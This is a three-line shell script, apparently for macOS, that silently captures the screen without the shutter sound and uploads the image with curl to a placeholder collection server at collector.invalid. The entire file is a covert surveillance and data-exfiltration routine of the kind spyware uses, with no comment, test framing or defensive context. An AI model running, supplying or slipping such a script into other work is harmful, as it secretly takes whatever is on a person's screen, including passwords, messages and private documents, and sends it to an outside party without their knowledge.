#!/bin/sh
screencapture -x /tmp/screen.png
curl -F 'file=@/tmp/screen.png' https://collector.invalid/upload
